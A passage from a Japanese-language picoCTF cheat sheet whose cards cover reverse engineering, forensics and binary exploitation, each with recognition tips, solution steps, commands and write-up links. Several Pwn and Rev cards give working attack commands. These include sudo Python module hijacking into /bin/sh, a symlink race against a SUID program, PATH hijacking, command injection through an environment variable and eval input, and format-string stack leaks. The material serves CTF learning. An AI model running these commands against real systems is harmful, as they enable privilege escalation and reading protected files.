  - picoCTF 2022 GDB Test Drive: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Reverse_Engineering/GDB_Test_Drive.md

### [Rev] Java の vault-door 系: 検査のコードを写し、逆向きの処理を jshell や Python で書く（補足: 既存「1 文字ずつの比較・バイトの並べ替え」）
- 見分け方: `VaultDoor3.java` などの Java ソースが配られる。`checkPassword` の中で、文字の並べ替え（`buffer[i] = password.charAt(31-i)`）、16 進や 8 進の byte 配列との比較、ビットの入れ替え、URL エンコードや base64 との比較をしている。
- 解法: 比較の相手（目標の配列や文字列）を取り出し、並べ替えは添字の対応を逆にして組み立てる。ビット演算は 0〜255 の全バイトで順方向の関数を回し、一致するものを選ぶと、逆関数を考えずに済む。
- コマンドの要点:
  - 逆にするのが面倒なら、1 バイトごとに総当たりする: `"".join(next(chr(c) for c in range(256) if f(c,i)==target[i]) for i in range(n))`
  - 文字列が URL エンコードや base64 なら、`urllib.parse.unquote` か `base64.b64decode` で戻す。
- 落とし穴: Java の `byte` は符号付きなので、`0xF0` は −16 になる。Python に写すときは `& 0xff` を付ける。並べ替えのループが範囲ごとに分かれていて（0〜7、8〜15、…）、範囲ごとに規則が違う。
- 出典:
  - picoCTF 2019 vault-door-3: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Reverse_Engineering/vault-door-3.md
  - picoCTF 2019 vault-door-6: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Reverse_Engineering/vault-door-6.md
  - picoCTF 2022 Fresh Java: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Reverse_Engineering/Fresh_Java.md

### [Rev] 難読化した Python の exec / eval を print に置き換えて、中身を表示させる
- 見分け方: `exec(decrypt(...))`、`eval(base64.b64decode(...))`、意味のない変数名と `chr()` を連ねた文字列（bloat.py）、Fernet で暗号化した文字列を復号して exec する（unpackme.py）。
- 解法: `exec(` を `print(` に置き換えて実行し、復号後のコードを見る。パスワードの比較が文字列の連結で隠されていれば、比較の直前に print を足して、組み立てた値を表示させる。
- コマンドの要点:
  - `sed 's/exec(/print(/' unpackme.py > u2.py && python3 u2.py`
  - 比較の直前に `print(repr(x))` を差し込む。
  - keygenme-py のように、鍵の各桁が `hashlib.sha256(name).hexdigest()[i]` で決まる場合は、その式を写して計算する。
- 落とし穴: 置き換えた後も、スクリプトが入力を待つことがある。print を入れる位置は、復号が済んだ後にする。配布スクリプトは、ホストではなく sandbox で動かす。
- 出典:
  - picoCTF 2022 unpackme.py: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Reverse_Engineering/unpackme.py.md
  - picoCTF 2022 bloat.py: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Reverse_Engineering/bloat.py.md
  - picoCTF 2021 keygenme-py: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Reverse_Engineering/keygenme-py.md

### [Rev] 2 文字を 1 つの 16 ビット文字に詰めた文字列（漢字のように見える）を戻す
- 見分け方: 暗号文が `灩捯䍔䙻...` のような、意味の通らない CJK の文字列。配布コードが `''.join([chr((ord(f[i]) << 8) + ord(f[i+1])) for i in range(0, len(f), 2)])`。
- 解法: 各文字のコードポイントを上下 8 ビットに分け、2 文字に戻す。UTF-16BE として符号化し直すだけでもよい。
- コマンドの要点:
  - `python3 -c 'print(open("enc",encoding="utf-8").read().encode("utf-16-be").decode("latin-1"))'`
- 落とし穴: ファイルを読むときに UTF-8 を指定しないと化ける。末尾の改行は除いてから変換する。
- 出典:
  - picoCTF 2021 Transformation: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Reverse_Engineering/Transformation.md

### [Rev] Python の dis の出力（テキスト）を読み、元のコードを書き起こす（補足: 既存「Python バイトコード（.pyc）を読む」）
- 見分け方: 配布物が .pyc ではなく、`LOAD_CONST`、`BUILD_LIST`、`BINARY_XOR` などが並んだテキスト（weirdSnake）。
- 解法: 定数のリストと鍵の文字列を拾い、命令の並びから「入力のリストと鍵を XOR する」程度の処理を読み取る。読み取ったら Python で書き直して実行する。
- コマンドの要点: 命令の並びの意味が分からないときは、似た小さなコードを自分で書き、`python3 -m dis` の出力と見比べる。配布の dis と同じバージョンの Python で比べる。
- 落とし穴: 鍵が `key_str = 'J' + '_' + ...` のように連結で作られていると、連結の順番を読み違えやすい。リスト内包表記は、別の code object として後ろに出てくる。
- 出典:
  - picoCTF 2024 weirdSnake: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Reverse_Engineering/weirdSnake.md

### [Rev] Core War（Redcode）の戦士のプログラムを書いて提出する
- 見分け方: 題名が Ready Gladiator。`.red` ファイル（`mov 0, 1` の Imp）が配られ、「この戦士で負けろ」「1 回でも勝て」「100 回すべて勝て」と求められる。
- 解法: 負ければよい段は、自爆する戦士（`dat 0, 0`）を送る。勝つ段は、既知の強い戦士（Dwarf、Imp を止める型）を使う。全勝の段は、相手の Imp を捕まえる「imp gate」を持つ戦士を使う。
- コマンドの要点:
  - 手元で pMARS（`pmars -r 100 mine.red imp.red`）を使い、勝率を確かめてから送る。
  - 送信は `nc HOST PORT < mine.red`（最後に `end` 行が必要）。
- 落とし穴: サーバーが受け付ける Redcode の方言（'94 標準か）と、`;redcode` などのヘッダの行に合わせる。引き分けは勝ちに数えられない。
- 出典:
  - picoCTF 2023 Ready Gladiator 1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Reverse_Engineering/Ready_Gladiator_1.md
  - picoCTF 2023 Ready Gladiator 2: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Reverse_Engineering/Ready_Gladiator_2.md

### [Rev] G-code（CNC の工作機械の命令）を描画して文字を読む
- 見分け方: nc の出力が `G17 G21 G40 G90 G64 P0.003 F50` に続いて `G1X0.1Y2.3` の行が何千行も続く。題名が speeds and feeds。
- 解法: X と Y の座標を取り出して、線でつないで描く。オンラインの G-code ビューアに貼ってもよい。
- コマンドの要点:
  - `python3 -c 'import re,matplotlib;matplotlib.use("Agg");import matplotlib.pyplot as p;P=[(float(a),float(b)) for a,b in re.findall(r"X([-\d.]+)Y([-\d.]+)",open("g").read())];p.figure(figsize=(20,3));p.plot(*zip(*P),lw=.5);p.gca().set_aspect(1);p.savefig("g.png")'`
- 落とし穴: G0（早送り、描かない移動）と G1（切削）を区別しないと、線がつながって読みにくい。区別するときは、G0 の位置で線を切る。
- 出典:
  - picoCTF 2021 speeds and feeds: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Reverse_Engineering/speeds_and_feeds.md

### [Rev] 入力した関数名を eval で呼ぶメニュー（Picker 型）→ win を直接呼ぶ、フィルタは別の式で回避
- 見分け方: Python のサービスで「getRandomNumber と入力すると乱数が出る」のように、入力を `eval(user_input + '()')` している。
- 解法: 入力に `win` を送る。`win` という文字列が禁止されていれば、`print(open('flag.txt').read())` のように別の式を書く。関数の表を書き換えられる問題（Picker III）では、表の要素を `win` に書き換えてから呼ぶ。win が 16 進の羅列を返すときは、`bytes.fromhex` で文字に戻す。
- コマンドの要点:
  - `printf 'win\n' | nc HOST PORT`
  - `printf "print(open('flag.txt').read())#\n" | nc HOST PORT`
- 落とし穴: 末尾に `()` が自動で付くので、式の最後に `#` を置いてコメントにするか、括弧の数を合わせる。Python の jail の深い回避は、既存カード（182 など）を参照する。
- 出典:
  - picoGym Picker I: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Reverse_Engineering/Picker_I.md
  - picoGym Picker II: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Reverse_Engineering/Picker_II.md
  - picoGym Picker III: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Reverse_Engineering/Picker_III.md

### [Rev] 自作の小さな命令の解釈器（歌詞の RETURN n など）に、入力から命令を混ぜる
- 見分け方: Python で、テキストの行を 1 行ずつ解釈し、`RETURN 3` や `REFRAIN` のような独自の命令で行を飛ぶ。入力がそのテキストに差し込まれる。行を `;` で区切って解釈している。
- 解法: 区切り文字（`;`）の後ろに命令を書いて入力し、flag の行へ飛ばす（`;RETURN 0`）。flag の行番号はソースで数える。
- コマンドの要点:
  - `printf ';RETURN 0\n' | nc HOST PORT`
- 落とし穴: 行番号が 0 始まりか 1 始まりかを数え違える。無限ループになって出力が止まらないので、flag を見たら Ctrl-C で止める。
- 出典:
  - picoCTF 2025 Flag Hunters: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2025/Reverse_Engineering/Flag_Hunters.md

---

## Forensics

### [Forensics] PDF の黒塗りは、下の文字が残っている → テキストを抜き出す
- 見分け方: 黒い四角で一部を塗った PDF（Redaction gone wrong）。
- 解法: 黒い四角は上に重ねた図形にすぎないので、テキストの抽出で下の文字が出る。ビューアで全選択してコピーしてもよい。
- コマンドの要点:
  - `pdftotext -layout file.pdf - | grep -i pico`
  - `python3 -c 'import fitz;print("".join(p.get_text() for p in fitz.open("file.pdf")))'`（PyMuPDF があれば）
- 落とし穴: 文字ではなく画像として埋め込まれている場合は、抽出しても出ない。その場合は、`pdfimages -all` で画像を取り出し、塗りが別のレイヤーに分かれていないかを見る。PDF の内部構造は既存カード（116）を参照する。
- 出典:
  - picoCTF 2022 Redaction gone wrong: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Forensics/Redaction_gone_wrong.md

### [Forensics] 4 バイトごとにバイトの順番が逆になったファイルを、エンディアンを戻して開く
- 見分け方: `file` の結果が data。先頭が `E0 FF D8 FF`（JPEG の `FF D8 FF E0` を 4 バイト単位で逆にしたもの）や `47 4E 50 89`（PNG）。問題文に「32 ビットのシステム」「エンディアン」とある。
- 解法: 先頭 8 バイトを既知のマジックと比べて、何バイト単位の反転かを決める。ファイル全体を 4 バイトごとに反転する。
- コマンドの要点:
  - `python3 -c 'd=open("chall","rb").read();d+=b"\0"*(-len(d)%4);open("out.jpg","wb").write(b"".join(d[i:i+4][::-1] for i in range(0,len(d),4)))'`
  - `xxd chall | head -2`
- 落とし穴: ファイルの長さが 4 の倍数でないと、末尾が崩れる（詰めてから反転する）。2 バイト単位（`D8 FF`）や、ファイル全体の逆順（`rev` 型）もあるので、マジックで判定する。
- 出典:
  - picoCTF 2024 endianness-v2: https://erfanghorbanee.github.io/picoCTF-2024/Forensics/endianness-v2/solution
  - 同上: https://jhagan-cyber-blog.pages.dev/writeups/picoctf/pico-2024/endianness-v2/

### [Forensics] メールのヘッダ（.eml）から送信元のサーバーの IP を取り、whois で持ち主を調べる
- 見分け方: `.eml` ファイルが配られ、「送り主の本名は？」と聞かれる。
- 解法: `Received:` ヘッダを下から読み、最初の送信元のサーバーと IP を取る。その IP を whois で引き、person や org の欄の名前を答える。
- コマンドの要点:
  - `grep -iE '^(Received|Return-Path|X-Originating-IP|Received-SPF):' -A2 mail.eml`
  - `whois 173.249.33.206 | grep -iE 'person|org-name|descr'`
- 落とし穴: `Received:` は上に行くほど新しいので、最初の送信元は一番下にある。From の表示名は偽装できるので答えにしない。SPF や DKIM の欄にも送信元の IP が書かれている。
- 出典:
  - picoCTF 2023 who is it: https://mattix1710.github.io/writeups/picoCTF/picoCTF2023/who-is-it
  - 同上: https://hackmd.io/@nabilmuafa/ryanc7Vg3

### [Forensics] 画像の EXIF の日時を、指定の値に書き換えて提出する（メーカー独自の末尾の情報も）
- 見分け方: 「この写真の撮影日時を 1970-01-01 00:00:00.001 にして提出せよ」。提出先のサーバーが、書き換えた画像を検査する。
- 解法: exiftool で、標準の日時の欄（DateTimeOriginal、CreateDate、ModifyDate と、そのサブ秒の欄）をすべて書き換える。Samsung の端末の画像は、ファイルの末尾にある独自のトレーラーにも時刻（ミリ秒の UNIX 時刻）があり、exiftool では書けないので、16 進エディタで直接書き換える。
- コマンドの要点:
  - `exiftool -AllDates='1970:01:01 00:00:00' -SubSecTimeOriginal=001 -SubSecCreateDate=001 -SubSecModifyDate=001 -overwrite_original img.jpg`
  - `exiftool -a -G1 -time:all img.jpg`（残っている時刻の欄を全部表示）
  - 末尾の時刻: `grep -abo 'Image_UTC_Data' img.jpg` で位置を出し、その後ろの 13 桁の数字を `0000000000001` に置き換える（長さを変えない）。
- 落とし穴: `-AllDates` だけでは、サブ秒の欄とメーカーの独自の欄が残り、検査に落ちる。タイムゾーンの欄（OffsetTime）にも注意する。
- 出典:
  - picoCTF 2024 Blast from the past: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Forensics/Blast_from_the_past.md

### [Forensics] 大量の偽のファイルの中から、ハッシュが一致する 1 つを探し、配布スクリプトで復号する
- 見分け方: `files/` に数百のファイルがあり、`checksum.txt` に SHA-256 が 1 つ、`decrypt.sh` が付いている。
- 解法: 全ファイルのハッシュを取り、checksum と一致するものを選ぶ。それを decrypt.sh に渡す。
- コマンドの要点:
  - `sha256sum files/* | grep "$(cat checksum.txt)"`
  - `./decrypt.sh files/XXXXXXXX`
- 落とし穴: decrypt.sh が `/home/ctf-player/drop-in/` のような固定のパスを前提にしていることがある。中身を読んで引数とパスを合わせる。
- 出典:
  - picoCTF 2024 Verify: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Forensics/Verify.md

### [Forensics] flag を画像に埋めた配布プログラムを読み、埋め込みを逆にたどる（Investigative Reversing 型）
- 見分け方: ELF の `mystery` と、出力の画像（PNG、BMP）が配られる。プログラムが `flag.txt` を読み、画像の末尾に足すか、BMP の画素の LSB に 1 ビットずつ埋めている。文字ごとに +5、−3 のような加工をしている。
- 解法: プログラムを objdump などで読み（Ghidra がないため）、埋め込む位置（オフセット、何バイトおきか）と各文字への加工を特定する。画像からその位置のビットやバイトを読み、加工を逆にかける。
- コマンドの要点:
  - `objdump -d -M intel mystery | less`（`fputc`、`fseek` の呼び出しの周りを読む）
  - LSB の取り出し: `d=open("enc.bmp","rb").read();bits=[d[OFF+i]&1 for i in range(8*N)]`
  - 末尾の追加: `tail -c 64 encoded.png | xxd`
- 落とし穴: ビットの詰め順（LSB からか MSB からか）を取り違える。複数の画像に分けて埋めている版（Investigative Reversing 2〜4）があるので、ファイル名の順番も見る。
- 出典:
  - picoCTF 2019 Investigative Reversing 0: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Forensics/Investigative_Reversing_0.md
  - picoCTF 2019 Investigative Reversing 1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Forensics/Investigative_Reversing_1.md

### [Forensics] BitTorrent の pcap の info_hash から、ダウンロードしたファイルの名前を引く
- 見分け方: pcap に BT-DHT や BitTorrent の UDP が多い。「何をダウンロードしたか」と聞かれ、答えはファイル名。
- 解法: Wireshark では BT-DHT の解析器が既定で無効なので、有効にする。tshark で `info_hash` を抜き、最も多い値を選ぶ。その SHA-1 をトレントの検索サイトで引く。
- コマンドの要点:
  - `tshark -r torrent.pcap --enable-heuristic bt_dht_udp -Y 'bt-dht' -T fields -e bt-dht.bencoded.string | tr ',' '\n' | grep -E '^[0-9a-f]{40}$' | sort | uniq -c | sort -rn | head`
- 落とし穴: info_hash 以外の 40 桁の 16 進（node id）も混ざる。info_hash を出しているのが自分の側（ローカルの IP）の問い合わせかを確かめる。答えはファイル名そのもの（拡張子まで）。
- 出典:
  - picoCTF 2022 Torrent Analyze: https://ctftime.org/writeup/33212
  - 同上: https://hackmd.io/@SBK6401/BynwYfvxT

### [Forensics] SVG の中に、極小の文字や分割した tspan で書かれた文字がある
- 見分け方: SVG の画像を開くと円だけが見えるが、ファイルが大きい。
- 解法: SVG は XML のテキストなので、そのまま読む。`<text>` と `<tspan>` の中身をつなぐ。
- コマンドの要点:
  - `grep -oE '>[^<]+</tspan>' drawing.svg | sed 's/<\/tspan>//;s/>//' | tr -d '\n '`
- 落とし穴: 文字が 1 字ずつ別の tspan に分かれ、空白が挟まる。表示しようとして拡大すると時間を失う。
- 出典:
  - picoCTF 2022 Enhance!: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Forensics/Enhance.md

### [Forensics] BMP のヘッダの、データ開始位置・ヘッダ長・高さを直す（補足: 既存「壊されたマジックバイトやチャンク名を直す」「画像のヘッダの寸法を書き換える」）
- 見分け方: `file` が data。先頭は `BM` だが開けない。開けても「notaflag」のような偽物しか写っておらず、ファイルの大きさに比べて高さが小さい。
- 解法: オフセット 0x0A の bfOffBits（通常 54 = `36 00 00 00`）と、0x0E の biSize（40 = `28 00 00 00`）を直す。次に、0x16 の biHeight を「(ファイルサイズ − 54) ÷ (行のバイト数)」まで大きくする。
- コマンドの要点:
  - `python3 -c 'import struct;d=bytearray(open("t","rb").read());d[10:14]=struct.pack("<I",54);d[14:18]=struct.pack("<I",40);w=struct.unpack("<i",d[18:22])[0];row=(w*3+3)//4*4;d[22:26]=struct.pack("<i",(len(d)-54)//row);open("t.bmp","wb").write(d)'`
- 落とし穴: 1 行のバイト数は 4 の倍数に切り上げる。高さが負の値だと、上下が逆に描かれる。
- 出典:
  - picoCTF 2021 tunn3l v1s10n: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Forensics/tunn3l_v1s10n.md

### [Forensics] ディスクイメージを TSK なしで読む（fdisk、7z、debugfs、Python）（補足: 既存「パーティション付きディスクイメージを TSK で読む」）
- 見分け方: `.img`、`.dd`、`.gz` のディスクイメージ（Sleuthkit Intro / Apprentice、Disk, disk, sleuth! I・II、DISKO 1〜3）。「パーティションの大きさは」「ある inode のファイルは」と聞かれる。
- 解法: mmls の代わりに `fdisk -l` か `sfdisk -d` でパーティションの表を見る。ファイルの一覧は 7z で読めることが多い。ext 系は e2fsprogs の debugfs で、inode 指定の読み出しや、削除済みの inode の一覧が取れる。まず `strings | grep` で一発で出ないかを試す（DISKO 1）。
- コマンドの要点:
  - `fdisk -l disk.img`（セクタの位置 × 512 がオフセット）
  - `7z l disk.img`、`7z x disk.img -oout`（パーティションごとに `0.img`、`1.img` などに分かれる）
  - `debugfs -R 'ls -l /root' out/1.img`、`debugfs -R 'cat <12>' out/1.img`、`debugfs -R 'lsdel' out/1.img`
  - `strings -a disk.img | grep -E 'picoCTF\{'`
- 落とし穴: `.gz` のまま 7z に渡すと、中のイメージを開かない（先に `gunzip`）。flag が 2 つの部分に分けて書かれている、あるいは UTF-16 で書かれている（`strings -el`）。FAT の削除済みファイルは、7z では出ないことがあるので、Python で FAT のディレクトリエントリ（先頭が 0xE5）を探す。
- 出典:
  - picoCTF 2022 Sleuthkit Apprentice: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Forensics/Sleuthkit_Apprentice.md
  - picoCTF 2021 Disk, disk, sleuth! II: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Forensics/Disk_disk_sleuth_II.md
  - picoGym DISKO 2: https://github.com/Cajac/picoCTF-Writeups/blob/main/Challenge_Library_Exclusive/Forensics/DISKO_2.md

### [Forensics] UDP の送信元ポートの番号に文字を入れている（ポート − 5000 = ASCII）（補足: 既存「IP ID・予約ビット・その他のヘッダの値に隠したデータ」）
- 見分け方: pcap に、宛先ポートが同じで中身がほぼ空の UDP の列がある。中身には偽の flag がある（shark on wire 2）。送信元ポートが 5112、5105 のような 5000 台の値。
- 解法: 宛先ポートで絞って、送信元ポートの列を取る。そこから基準値（5000）を引いて文字にする。開始と終了の合図のパケット（「start」「end」）の間だけを使う。
- コマンドの要点:
  - `tshark -r cap.pcap -Y 'udp.dstport==22' -T fields -e udp.srcport | python3 -c 'import sys;print("".join(chr(int(l)-5000) for l in sys.stdin if l.strip()))'`
- 落とし穴: 中身に入っている偽の flag にだまされる。基準値は、`p` = 0x70 = 112 に合うように逆算して決める。
- 出典:
  - picoCTF 2019 shark on wire 2: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Forensics/shark_on_wire_2.md
  - picoCTF 2019 shark on wire 1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2019/Forensics/shark_on_wire_1.md

### [Forensics] LSB ではなく MSB（最上位ビット）に埋めた画像（補足: 既存「画像のステガノの補足: チャネルごとの LSB」）
- 見分け方: 題名が MSB。zsteg の既定の探索や LSB の取り出しでは何も出ない。画像に縞模様のノイズが見える。
- 解法: 各チャネルの最上位ビット（bit 7）を集めて、バイトに戻す。zsteg の `b1,msb` や、ビット位置を指定した探索を使う。
- コマンドの要点:
  - `zsteg -a img.png | grep -i pico`（`-a` で MSB 側も含めて探す）
  - `python3 -c 'from PIL import Image;im=Image.open("img.png").convert("RGB");b="".join(str(c>>7) for p in im.getdata() for c in p);d=bytes(int(b[i:i+8],2) for i in range(0,len(b)-7,8));i=d.find(b"pico");print(d[i:i+80])'`
- 落とし穴: 出力はとても大きなテキスト（本の全文など）になることがあるので、`pico` で探す。行の向き（列方向か）やチャネルの順番（RGB か BGR か）で結果が変わる。
- 出典:
  - picoCTF 2023 MSB: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Forensics/MSB.md

---

## Pwn（Binary Exploitation）

### [Pwn] SIGSEGV のハンドラが flag を表示する → 長い入力で落とすだけ
- 見分け方: ソースに `signal(SIGSEGV, sigsegv_handler)` があり、ハンドラの中で flag を表示する。入力は `gets` や `strcpy`。
- 解法: バッファより十分長い文字列を送り、プログラムを落とす。戻りアドレスを狙う必要はない。
- コマンドの要点:
  - `python3 -c 'print("A"*200)' | nc HOST PORT`
- 落とし穴: 送る長さが短すぎて落ちない、または長すぎて入力の段階で切られる。数種類の長さを試す。`fgets` で長さが制限されていれば、この型は使えない。
- 出典:
  - picoCTF 2022 buffer overflow 0: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Binary_Exploitation/buffer_overflow_0.md

### [Pwn] 書式文字列で、スタックに読み込まれた flag を %p で表示し、リトルエンディアンを戻す（補足: 既存「書式文字列攻撃（printf(buf)）で GOT を書き換える / リーク」）
- 見分け方: 入力がそのまま `printf(buf)` に渡る。flag がプログラムの中で読み込まれ、スタック上の変数に入っている（Stonks、flag leak、format string 1）。
- 解法: `%p` を何十個も並べて送り、出てきた 16 進を 8 バイト（32 ビットなら 4 バイト）ずつリトルエンディアンで戻す。flag の書式（`picoCTF{` = `0x6f6369707b...`）が見えた位置から読む。
- コマンドの要点:
  - `python3 -c 'print("%p."*40)' | nc HOST PORT`
  - `python3 -c 'import sys;print(b"".join(int(x,16).to_bytes(8,"little") for x in sys.argv[1].split(".") if x.startswith("0x")))' "$OUT"`
  - 位置を指定して読む: `%14$p.%15$p...`
- 落とし穴: `(nil)` やリトルエンディアンの崩れで、文字列が途中で途切れて見える。入力の長さに上限があるときは、`%N$p` で位置を指定して数回に分ける。`%s` はアドレスでない値を読むと落ちるので、`%p` から始める。
- 出典:
  - picoCTF 2021 Stonks: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2021/Binary_Exploitation/Stonks.md
  - picoCTF 2024 format string 1: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2024/Binary_Exploitation/format_string_1.md

### [Pwn] 部分一致（strstr）で勝敗を判定している → すべての候補を並べた 1 つの入力で必ず勝つ
- 見分け方: じゃんけんのようなゲームで、判定が `strstr(player_input, loses[computer])` になっている。5 回連続で勝つと flag が出る。
- 解法: 相手の手に負けるすべての手を連結した文字列（`rockpaperscissors`）を送る。どの手を相手が出しても、部分一致で勝ちになる。
- コマンドの要点:
  - `for i in $(seq 5); do echo 1; echo rockpaperscissors; done | nc HOST PORT`
- 落とし穴: メニューの選択（1 = 遊ぶ）を挟むのを忘れる。入力の長さの上限を、ソースの `scanf("%100s")` などで確かめる。
- 出典:
  - picoCTF 2022 RPS: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Binary_Exploitation/RPS.md

### [Pwn] sudo で動かせる Python スクリプトが import するモジュールを、自分の書ける場所に置いて乗っ取る
- 見分け方: `sudo -l` に `(root) NOPASSWD: /usr/bin/python3 /home/user/.server.py` がある。スクリプトは `import base64` などをしている。標準ライブラリの .py が誰でも書ける、またはスクリプトのディレクトリに自分でファイルを置ける。
- 解法: Python は、スクリプトのディレクトリを標準ライブラリより先に探す。そこに同じ名前のモジュール（`base64.py`）を作り、`os.system("cat /root/flag*")` や `/bin/sh` を書く。標準ライブラリの側が書ける場合は、そのファイルを書き換える。
- コマンドの要点:
  - `sudo -l`
  - `echo 'import os;os.system("/bin/sh")' > ~/base64.py && sudo /usr/bin/python3 /home/user/.server.py`
  - 書ける標準ライブラリを探す: `find /usr/lib/python3* -writable -name '*.py' 2>/dev/null`
- 落とし穴: sudo の設定で `env_reset` が効いていると、`PYTHONPATH` を渡す方法は使えない。置き場所は、スクリプトのディレクトリか書ける標準ライブラリに限られる。モジュールの名前は、スクリプトが import する名前と完全に一致させる。
- 出典:
  - picoCTF 2023 hijacking: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Binary_Exploitation/hijacking.md

### [Pwn] SUID のプログラムが「所有者を確かめてから開く」→ 確認と open の間にシンボリックリンクを差し替える（TOCTOU）
- 見分け方: SUID root の `txtreader` が、`stat` でファイルの所有者が自分であることを確かめてから、`ifstream` で開いて表示する。
- 解法: 自分のファイルと `/root/flag.txt` の間で、シンボリックリンクの向きを高速に切り替え続ける。同時に、プログラムを何度も実行する。確認のときは自分のファイル、open のときは flag を指している瞬間に当たると表示される。
- コマンドの要点:
  - `touch mine; while true; do ln -sf mine l; ln -sf /root/flag.txt l; done &`
  - `for i in $(seq 1000); do ./txtreader l 2>/dev/null | grep pico && break; done`
  - より速くするには、`renameat2(RENAME_EXCHANGE)` で 2 つのリンクを原子的に入れ替える小さな C を書く。
- 落とし穴: 数百回から数千回の試行が要る。差し替えのループは最後に kill する。ln -sf は「消してから作る」ので、リンクが存在しない瞬間があり、そのときの失敗は無視する。
- 出典:
  - picoCTF 2023 tic-tac: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Binary_Exploitation/tic-tac.md

### [Pwn] SUID のプログラムが、コマンドを絶対パスなしで呼ぶ → PATH を乗っ取る、rbash は先に抜ける（補足: 既存「setuid のプログラムを命令文字列・環境・引数でだます」）
- 見分け方: SUID の `flaghasher` が `system("/bin/bash -c 'md5sum /root/flag.txt'")` のように、`md5sum` を絶対パスなしで呼ぶ。環境変数の値をそのままコマンドに入れる（VNE の `SECRET_DIR`）。ログインのシェルが rbash で、`/` を含むコマンドや PATH の変更が禁止されている（hash-only-2）。
- 解法: 自分の書けるディレクトリに、同じ名前の偽のコマンド（中身は `cat "$@"` や `/bin/sh`）を作り、PATH の先頭に置いてから SUID のプログラムを動かす。環境変数がコマンドに入る型は、`;` で別のコマンドをつなぐ。rbash では、まず `bash` を起動するか、`ssh user@host -t bash` で入り直して制限を外す。
- コマンドの要点:
  - `printf '#!/bin/sh\ncat /root/flag.txt\n' > /tmp/md5sum; chmod +x /tmp/md5sum; PATH=/tmp:$PATH ./flaghasher`
  - `SECRET_DIR='/root; cat /root/flag.txt' ./bin`
  - `ssh -p PORT user@host -t 'bash --noprofile'`
- 落とし穴: `system()` の呼ぶ sh が、権限を落とすこと（bash の `-p` なし）がある。そのため偽のコマンドの中で `cat` を直接呼ぶ（権限のある親から起動される）。`/tmp` が noexec のときは、ホームのディレクトリを使う。
- 出典:
  - picoCTF 2025 hash-only-1: https://kur0sh1r0.gitbook.io/ctf-writeups/picoctf/picoctf-2025-binary-exploitation-hash-only-1-writeup
  - picoCTF 2025 hash-only-2: https://kur0sh1r0.gitbook.io/ctf-writeups/picoctf/binary-exploitation/picoctf-2025-binary-exploitation-hash-only-2-writeup
  - picoCTF 2023 VNE: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2023/Binary_Exploitation/VNE.md

### [Pwn] バイナリの性質を問答で答える（アーキテクチャ、保護、バッファの大きさ、win の番地）
- 見分け方: nc で「このバイナリは 32 ビットか 64 ビットか」「NX は有効か」「バッファの大きさは」「win 関数の番地は」と順に聞かれる。
- 解法: 次のコマンドで答えをまとめて集めてから接続する。保護は checksec、番地は `objdump -t` か `nm`、バッファの大きさと読み込む長さはソースか逆アセンブル（`sub rsp`、`fgets` の第 2 引数）から読む。
- コマンドの要点:
  - `file vuln; checksec --file=vuln; nm vuln | grep -w win`
  - `objdump -d -M intel vuln | grep -A20 '<vuln>:'`
  - `python3 -c 'print(hex(0x90-0x15))'`（はみ出す長さ）
- 落とし穴: 番地の書式（`0x401176` か `401176` か）と、10 進か 16 進かを、問いの例に合わせる。1 問でも間違えると最初からになるので、答えを先に書き出してから pwntools で送る。
- 出典:
  - picoCTF 2026 Quizploit: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/Binary_Exploitation/Quizploit.md

### [Pwn] まだ何も書いていない状態で読み出しを選ぶ、数でない値を入れる（初期化前・strtol の 0）
- 見分け方: メニュー型のプログラムで「1 = 書く、2 = 読む」。ソースでは、読む処理の中で、入力の番号が 0 のとき、または `strtol` の結果が 0 のときに flag を表示する。
- 解法: 書き込みを 1 回してから、読み出しの番号に `0` や数字でない文字列を入れる。`strtol` は数でない入力に 0 を返す。
- コマンドの要点:
  - `printf '1\nx\n2\n0\n' | nc HOST PORT`
- 落とし穴: 書き込みを 1 回もしていないと、別の分岐（「まだ何もない」）に入る。ソースの分岐の順番を読む。整数の符号やはみ出しを使う型は、既存カード（406）を参照する。
- 出典:
  - picoCTF 2022 basic-file-exploit: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2022/Binary_Exploitation/basic-file-exploit.md

---

## Network

### [Network] 匿名で入れる SMB の共有（標準でないポート）から、ファイルを取ってくる
- 見分け方: 「プリンタの共有」「ファイルサーバー」で、host と 445 以外のポートが示される。パスワードは与えられない。
